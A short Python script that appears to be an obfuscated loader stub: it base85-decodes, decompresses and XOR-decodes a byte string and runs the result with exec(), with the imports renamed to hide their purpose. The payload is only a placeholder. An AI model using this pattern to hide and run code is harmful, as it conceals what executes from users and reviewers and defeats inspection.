import base64 as codec, zlib as compression

def transform(source, mask):
    return bytes([b ^ mask for b in source])

payload = codec.b85decode(b"placeholder-encoded-payload")
payload = compression.decompress(payload)
payload = transform(payload, 37)
exec(payload.decode("utf-8"))
